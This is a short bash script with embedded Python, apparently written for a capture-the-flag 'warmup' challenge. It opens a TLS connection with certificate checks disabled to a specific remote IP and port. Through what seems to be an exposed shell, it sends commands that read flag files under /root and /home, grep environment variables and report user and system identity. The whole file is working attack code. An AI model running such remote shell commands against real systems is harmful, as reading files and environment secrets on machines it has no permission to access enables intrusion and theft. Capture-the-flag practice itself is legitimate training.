#!/bin/bash
# warmup 远程打靶：Kali DNS 断，直连真实 IP（SNI=域名）读 flag
cd /home/kali/ctf/warmup
python3 <<'PYEOF'
import socket, ssl, time
host = "7egamupqbu6765hgwfhpofaoge.env.ctf2.wetolink.com"
ip = "117.21.200.176"
port = 9997
ctx = ssl.create_default_context()
ctx.check_hostname = False
ctx.verify_mode = ssl.CERT_NONE
s = ctx.wrap_socket(socket.create_connection((ip, port), timeout=15), server_hostname=host)
print("[CONNECTED]")
s.settimeout(5)
time.sleep(0.5)
try:
    print("BANNER:", repr(s.recv(4096)[:300]))
except Exception as e:
    print("banner:", type(e).__name__, e)
s.sendall(b"cat /flag* /flag.txt /home/*/flag* /root/flag* flag* 2>/dev/null; echo '---ENV---'; env | grep -i flag; echo '---ID---'; id; uname -a\n")
time.sleep(1)
out = b""
try:
    while True:
        d = s.recv(4096)
        if not d:
            break
        out += d
except Exception:
    pass
print("=== OUTPUT ===")
print(out.decode(errors='replace'))
s.close()
PYEOF
